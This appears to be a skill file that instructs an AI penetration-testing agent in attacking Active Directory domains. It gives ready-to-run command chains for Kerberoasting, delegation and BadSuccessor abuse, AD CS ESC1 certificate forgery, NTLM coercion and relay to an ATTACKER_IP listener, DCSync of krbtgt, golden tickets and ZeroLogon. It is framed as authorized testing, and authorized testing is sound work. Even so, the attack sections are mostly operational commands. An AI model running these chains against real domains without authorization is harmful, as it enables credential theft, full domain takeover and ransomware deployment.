---
name: active_directory
description: Domain and Kerberos assessment across Active Directory: roasting, delegation abuse, AD CS (ESC1-ESC17), NTLM coercion plus relay, DACL abuse, and credential extraction
mitre_attack: T1558.003, T1550.003, T1649, T1557, T1003.006
triggers: "active directory, kerberos, ldap, ntLM, smb"
---

# Active Directory Domains

Active Directory falls to misconfiguration, not memory corruption. A service account that can be roasted, a delegation flag nobody cleared, a certificate template with a flaw, an ACL that grants too much: any one of those turns an ordinary low-privilege domain user into Domain Admin.

Plan on holding valid domain credentials, or on having a foothold from which you can coerce some. Plan also on finishing at DCSync or at a forged ticket; those are the ends of nearly every path. What you are testing is the identity plane (Kerberos, LDAP, NTLM, SMB, AD CS). The marketing site in front of it is somebody else's target.

## Attack Surface

**Services on each domain controller**
- Kerberos (88/tcp+udp), LDAP/LDAPS (389/636), Global Catalog (3268/3269)
- SMB (445), RPC/DCE endpoint mapper (135) + high dynamic ports, NetBIOS (137-139)
- DNS (53), AD-integrated, often allowing dynamic updates (ADIDNS)
- WinRM (5985/5986), RDP (3389), MSSQL (1433) on member servers
- AD CS: Certificate Authority + web enrollment (`/certsrv`, `/ADPolicyProvider_CEP_*`, ES/CES)

**Principals and the objects they own**
- Users, computers (`$` accounts), gMSA/sMSA, dMSA (`msDS-DelegatedMSAState`, `msDS-ManagedAccountPrecededByLink`), groups, GPOs, OUs, trusts
- `servicePrincipalName`, `userAccountControl` flags, `msDS-AllowedToDelegateTo`, `msDS-AllowedToActOnBehalfOfOtherIdentity`, `msDS-KeyCredentialLink`
- DACLs on objects (GenericAll/GenericWrite/WriteDacl/WriteOwner/AddSelf)

**Trust boundaries**
- Intra-forest (parent/child), inter-forest, external, SID history
- `MachineAccountQuota` (default 10, so any user can join computer accounts)

## Reconnaissance

Start with what answers before authentication.

**Anonymous / pre-authentication (no creds)**
```
# Domain + naming context from LDAP rootDSE
nmap -Pn -p 389 --script ldap-rootdse <DC>
# SMB null session / signing / OS
nmap -Pn -p445 --script "smb-os-discovery,smb2-security-mode" <DC>
enum4linux-ng -A <DC>
# Username-less user enum via Kerberos pre-auth
kerbrute userenum -d <DOMAIN> --dc <DC> users.txt
```

**Enumeration as any valid user**
```
nxc ldap <DC> -u <USER> -p <PASS>                       # confirm creds + domain info
nxc smb <SUBNET> -u <USER> -p <PASS> --shares           # readable/writable shares
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --pass-pol
ldapdomaindump ldap://<DC> -u '<DOMAIN>\<USER>' -p <PASS>
```

**BloodHound graph (worth more than every other step)**
```
bloodhound-ce-python -d <DOMAIN> -u <USER> -p <PASS> -c All -ns <DC_IP> --zip
# or, remote SharpHound-equivalent collector:
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound --collection-method All --dns-server <DC_IP>
```
Import the zip into BloodHound (CE) and run the bundled "Shortest paths to Domain Admins" / "Owned principals" queries before you touch anything else. The graph usually names the path you would otherwise spend hours guessing at.

## Key Vulnerabilities

### Kerberos Roasting

**Kerberoasting** needs nothing beyond a valid user. Ask the KDC for a service ticket against any account holding an SPN (RC4, `$krb5tgs$23$`) and crack it offline. The passwords worth attacking are the ones a human picked for a service account. Machine accounts rarely crack.
```
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt
# or impacket
GetUserSPNs.py -request -dc-ip <DC_IP> <DOMAIN>/<USER>:<PASS> -outputfile kerb.txt
hashcat -m 13100 kerb.txt wordlist.txt
```

**AS-REP Roasting** works with no credentials at all, given two things: `DONT_REQ_PREAUTH` set on the account, and the username already known. The KDC returns a `$krb5asrep$23$` blob, and that blob cracks offline.
```
GetNPUsers.py <DOMAIN>/ -usersfile users.txt -no-pass -dc-ip <DC_IP>
hashcat -m 18200 asrep.txt wordlist.txt
```

**Targeted Kerberoasting** is the move when you hold GenericAll/GenericWrite over a user: add an SPN, roast it, then remove the SPN again.

### Delegation Abuse

Three delegation shapes, plus a fourth that is not delegation at all but behaves like it.

- **Unconstrained** (`TRUSTED_FOR_DELEGATION`): own the host, then coerce a DC or DA into authenticating to it (PrinterBug/PetitPotam). Lift their TGT out of LSA and replay it. DCSync follows.
- **Constrained** (`msDS-AllowedToDelegateTo`): S4U2Self+S4U2Proxy lets you impersonate any user against the listed SPN. Widen what you can reach by switching the SPN service class (`cifs`/`host`/`ldap`).
- **RBCD** (`msDS-AllowedToActOnBehalfOfOtherIdentity`): write access over a computer object plus `MachineAccountQuota>0` is the whole requirement. Create a fake computer, set RBCD, then S4U yourself an admin ticket for that host.
```
# RBCD chain
addcomputer.py -computer-name FAKE$ -computer-pass P@ss <DOMAIN>/<USER>:<PASS>
rbcd.py -delegate-from FAKE$ -delegate-to TARGET$ -action write <DOMAIN>/<USER>:<PASS>
getST.py -spn cifs/target.<DOMAIN> -impersonate Administrator <DOMAIN>/FAKE$:P@ss
```

**BadSuccessor (dMSA)** applies wherever the domain runs at least one Windows Server 2025 DC. Hold `CreateChild`/`GenericAll`/`WriteDacl`/`WriteOwner` on an OU and you can create a delegated Managed Service Account in "migration" state (`msDS-DelegatedMSAState: 2`), then aim its `msDS-ManagedAccountPrecededByLink` at any account you like, `Administrator` or a DC machine account included. The KDC derives the predecessor's keys for that dMSA, so reading the dMSA password hands you the target's authority. No Kerberos-delegation flags, no SPNs, nothing on the victim side.
```
# 1. Find OUs you can create dMSAs in + confirm a WS2025 DC exists
badsuccessor.py <DOMAIN>/<USER>:<PASS> -action search
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor      # same enumeration via NetExec
# 2. Create the dMSA linked to the victim (default target: Administrator)
badsuccessor.py <DOMAIN>/<USER>:<PASS> -action add -target-ou "OU=x,DC=dom,DC=local" -target-account 'DC01$'
# 3. Retrieve the dMSA managed password (gMSA-style) and request tickets as it —
#    in migration state they carry the predecessor's keys -> act as DC01$/Administrator
nxc smb <DC> -u <USER> -p <PASS> --gmsa                 # gMSA/dMSA password read
```

### AD CS and the ESC1-ESC17 family

No other area pays as well right now. One misconfigured template moves a low-privilege user to DA, and the certificate survives every password reset afterwards. Enumerate before anything else; the rest is mechanical.
```
certipy find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC_IP> -vulnerable -stdout
```
- **ESC1**: the template accepts an enrollee-supplied SAN alongside a client-auth EKU. Request a certificate naming `administrator`:
  ```
  certipy req -u <USER>@<DOMAIN> -p <PASS> -ca <CA> -template <T> -upn administrator@<DOMAIN>
  certipy auth -pfx administrator.pfx -dc-ip <DC_IP>          # → NT hash / TGT
  ```
- **ESC8**: relay NTLM into the CA's web-enrollment endpoint (coerce a DC, relay into `/certsrv`), take a DC certificate, then DCSync.
- **ESC others**: ESC2/3 (any-purpose/enrollment-agent), ESC4 (a writable template DACL, which lets you build ESC1 yourself), ESC6 (`EDITF_ATTRIBUTESUBJECTALTNAME2` on the CA), ESC7 (CA officer rights), ESC9/10 (weak cert mapping), ESC11 (RPC relay), ESC13 (issuance-policy→group), ESC15 (app-policy on v1 templates). `certipy find -vulnerable` flags each of them.

### NTLM Coercion & Relay

Get a privileged machine to authenticate to you, then relay that NTLM authentication to a service that does not enforce signing or EPA. The usual relays are LDAP, AD CS, and SMB.
```
# 1. Start the relay (LDAP → RBCD, or AD CS → cert)
ntlmrelayx.py -t ldap://<DC> --delegate-access --no-dump
ntlmrelayx.py -t http://<CA>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
# 2. Coerce a target to authenticate
coercer coerce -u <USER> -p <PASS> -t <TARGET> -l <ATTACKER_IP>
PetitPotam.py -u <USER> -p <PASS> <ATTACKER_IP> <DC>          # MS-EFSR
printerbug.py <DOMAIN>/<USER>:<PASS>@<TARGET> <ATTACKER_IP>   # MS-RPRN
```
A separate harvest lives on the broadcast segment: Responder-driven LLMNR/NBT-NS/mDNS poisoning collects NetNTLMv2 hashes for offline cracking or for relay.

### DACL / Object Abuse

BloodHound edges are the map; work outward from the ones you own.

- **GenericAll/GenericWrite** over a user: go for a targeted Kerberoast, or Shadow Credentials (`msDS-KeyCredentialLink` via Certipy/pywhisker → PKINIT → NT hash).
- **WriteDacl/WriteOwner**: grant yourself GenericAll, then take DCSync rights on the domain object.
- **ForceChangePassword**: set the target's password to something of your choosing.
- **AddMember** on a privileged group: join it.
- **GPO edit rights**: plant an immediate scheduled task, or local admin, on the linked OUs.
```
# Shadow Credentials (no password reset needed, stealthier)
certipy shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC_IP>
# bloodyAD for generic DACL edits
bloodyAD -u <USER> -p <PASS> -d <DOMAIN> --host <DC> add genericAll <TARGET_DN> <USER>
```

### Credential Access and Domain Dominance

- **DCSync** works with replication rights (`DS-Replication-Get-Changes*`) and returns any hash or all of them, `krbtgt` included:
  ```
  secretsdump.py <DOMAIN>/<USER>:<PASS>@<DC> -just-dc-user krbtgt
  nxc smb <DC> -u <USER> -p <PASS> --ntds        # full NTDS.dit
  ```
- **Golden / Silver / Diamond ticket** (`krbtgt` hash, service acct hash): forged TGTs and STs, and the usual way to keep access.
- **Pass-the-Hash / OverPass-the-Hash / Pass-the-Ticket**: reuse an NT hash or a Kerberos ticket with no plaintext anywhere.
- **LAPS / gMSA**: where `ms-Mcs-AdmPwd` or `msDS-ManagedPassword` is readable, local admin or service credentials come with it.

### Unauthenticated CVEs you may meet (patch-dependent)

- **ZeroLogon** (CVE-2020-1472): MS-NRPC's crypto is weak enough that an attacker can reset the DC machine account password to null, which is instant DA on an unpatched DC.
  ```
  nxc smb <DC_IP> -u '' -p '' -M zerologon            # non-destructive check
  ```
  How to prove it without breaking the domain: exploit, DCSync *one* target right away (say `krbtgt`) to demonstrate DA, then **restore the original machine-account hash immediately** (dump it through the null session first). A null password left behind breaks AD replication, so the restore is part of the exploit, not cleanup afterwards.
- **noPac** (CVE-2021-42278/42287): `sAMAccountName` spoofing, ending in a DC impersonation. Requirements are `MachineAccountQuota>0` and a DC missing KB5008103. Community `noPac` PoCs automate the chain: create a machine account, rename its `sAMAccountName` to a bare DC name (no `$`), request a TGT (PAC-less, for the DC), rename again, point S4U2self at the DC SPN, and the returned ticket carries the DC's PAC, ready for DA use. DC patch level is the tripwire; recent builds flag it with `nxc smb <DC> -u <USER> -p <PASS> -M no_pac`.
- **PrintNightmare** (CVE-2021-1675/34527), **PetitPotam** (unauth MS-EFSR pre-KB5005413).
Check the version and patch level first. Firing these causes damage.

## Advanced Techniques

- **UnPAC-the-hash**: pull a user's NT hash out of a PKINIT/cert authentication. Certipy `auth` prints it.
- **sAMAccountName spoofing** chain (noPac) where `MachineAccountQuota>0` and the DCs are unpatched.
- **SID history injection** across trusts, for escalation between domains and forests.
- **ADIDNS poisoning**: add wildcard records over authenticated LDAP and catch name resolution.
- **Timeroast**: crack computer-account passwords over NTP wherever the DC answers MS-SNTP.

## Testing Methodology

1. **Check the foothold.** Prove the creds (`nxc ldap/smb`) and write down the privileges attached to them. Note `MachineAccountQuota` and the password policy while you are there.
2. **Graph before you move.** Collect into BloodHound first, mark the foothold principal owned, then read the DA paths.
3. **Harvest quietly.** AS-REP roast (nothing required), Kerberoast, readable LAPS/gMSA, and GPP passwords left in SYSVOL.
4. **Sweep AD CS.** `certipy find -vulnerable` is often the shortest route in, and it does not depend on the graph.
5. **Walk the DACL edges.** Follow each BloodHound edge from owned toward high value. Prefer Shadow Credentials over a password reset: reversible, and quieter.
6. **Read the delegation.** Unconstrained, constrained, RBCD, and dMSA (BadSuccessor), then chain coercion in wherever a privileged authentication is needed.
7. **Coerce and relay**, only where signing/EPA is off. Decide the relay target (LDAP/AD CS) before you fire.
8. **Prove domain dominance**, then stop. DCSync `krbtgt` or a target user; persist with a golden ticket only if the engagement scope allows it.

## Validation

1. Surface the misconfiguration itself (SPN, `userAccountControl` flag, template flags, ACE, missing patch) using the raw output from the enumerating tool.
2. Show the privilege you actually gained: a cracked service-account password, a certificate that authenticates as a privileged user, or an NT hash out of DCSync.
3. Lay out the whole chain (owned principal → edge/misconfig → escalation step → resulting access) with commands and evidence at each hop.
4. Attach the impact to a named identity (e.g. "user `svc-sql` → Domain Admins") instead of a generic "AD is misconfigured".
5. For coercion/relay, show both halves landing: the coerced authentication and the relayed action.

## False Positives

- A Kerberoastable SPN on a **machine account**. That password is 120 random characters, so it will not crack, and the SPN alone is no finding.
- BadSuccessor rights held exclusively by Domain Admins/Administrators/SYSTEM (`badsuccessor.py -action search` already filters those out), or a domain with no Windows Server 2025 DC in it.
- `certipy find` calling a template ESC-vulnerable while enrollment rights exclude your principal. Read the `Enrollment Rights` / `Requires Manager Approval` fields.
- Delegation flags present, but the account is disabled or the target SPN is unreachable.
- A relay target that enforces SMB/LDAP signing or channel binding (EPA). The relay dies and nothing is exploitable.
- Every DC patched, with the ZeroLogon/noPac/PetitPotam checks all answering "not vulnerable".
- A "writable" share whose content sits on a redirected or quarantined path, with nothing usable in it.

## Impact

- Domain-wide compromise, and frequently forest-wide: every object, credential, and data store becomes read/write.
- Access that outlives patching, via golden tickets, forged certificates, or SID history.
- Lateral movement into every domain-joined host: file servers, databases, hypervisors.
- Ransomware blast radius, because DA is the standard pivot for rolling out across a domain.

## Pro Tips

1. Prefer BloodHound to brute force. The graph collapses hours of guessing into one named path, and marking owned nodes is what makes the next query useful.
2. Run AS-REP roasting and `certipy find` early. Both are quiet, and one of them needs no credentials at all.
3. Holding write access, choose Shadow Credentials over a password reset: reversible, no lockout, no plaintext needed.
4. Fix clock skew before any Kerberos work (`sudo ntpdate <DC>`, or `faketime`). `KRB_AP_ERR_SKEW` will kill every ticket operation you attempt.
5. Use FQDNs, and point `/etc/resolv.conf` at the DC (or pass `--dns-server`). Kerberos and LDAP referrals break on bare IPs.
6. Treat `nxc` (NetExec) as the CrackMapExec replacement, since CME is unmaintained. Its `--gen-relay-list`, `--bloodhound`, and `-M` modules cover most of what you need.
7. Bring in `nmap` (service/port discovery) and the `authentication_jwt` skill wherever the domain fronts web SSO (ADFS/SAML).

## Tooling

**None of the AD tools below ship in the sandbox by default.** The base is Kali-rolling, but only web-focused tooling gets installed. Install what the task needs; `pipx`, `pip`, `go`, `git`, and Kali's apt repos are all present. AD testing also requires **network reachability to the target DC/subnet**, and the default web-target sandbox generally does not provide it. Check connectivity before you install anything.

```
# Python identity toolkit (impacket = GetUserSPNs/GetNPUsers/secretsdump/ntlmrelayx/getST/addcomputer/rbcd)
pipx install impacket
pipx install netexec            # nxc — CME successor: ldap/smb/winrm enum, roasting, bloodhound, ntds
pipx install certipy-ad         # AD CS enum + ESC1-ESC17 abuse, shadow credentials
pipx install bloodhound-ce      # bloodhound-ce-python collector (BloodHound CE ingestor)
pipx install coercer            # multi-protocol coercion (MS-EFSR/RPRN/DFSNM/FSRVP)
pipx install bloodyAD           # DACL / LDAP object edits over LDAP
pipx install ldapdomaindump     # LDAP dumper (bloodhound.py author)
go install github.com/ropnop/kerbrute@latest   # kerbrute (Go) — user enum / pre-auth brute

# Kali apt packages
sudo apt-get install -y smbclient ldap-utils krb5-user enum4linux-ng responder hashcat john
```

- **NetExec (`nxc`)**: a single client for enum and exec over smb/ldap/winrm/mssql. Use it to check credentials, hunt shares, and fire `--kerberoasting`, `--bloodhound`, `--ntds`.
- **impacket**: the scriptable primitives everything else builds on (roasting, S4U, relay, secretsdump, ticket forging).
- **Certipy**: the AD CS tool, covering `find -vulnerable`, `req`, `auth`, `shadow`, and relay, with the full ESC1-ESC17 set.
- **BloodHound CE + collector**: attack-path graphing, and the first move once you hold a valid credential.
- **Responder / ntlmrelayx / Coercer / PetitPotam**: the chain from poisoning through coercion to relay. It needs L2 access or a target you can coerce.
- **badsuccessor.py** (recent impacket `examples/`) plus NetExec `-M badsuccessor`: finding dMSA/BadSuccessor OUs, then exploiting them.
- **hashcat / john**: offline cracking of roasted `$krb5tgs$`/`$krb5asrep$` blobs, modes `13100` / `18200`.

Practitioners often reach for GUI BloodHound and Windows-side C# tooling (SharpHound, Rubeus, Certify, PowerView). In this sandbox, use the Python/Linux equivalents instead: `bloodhound-ce-python`, impacket, Certipy, `nxc`.

## Summary

Treat AD as a graph problem. Begin with a valid credential, map the paths in BloodHound, then chain misconfigurations together (roastable accounts, delegation flags, vulnerable certificate templates, coercion plus relay, permissive DACLs) until DCSync or a forged ticket is within reach. What falls is the identity plane (Kerberos/LDAP/NTLM/SMB/AD CS). The perimeter is not what you attack.
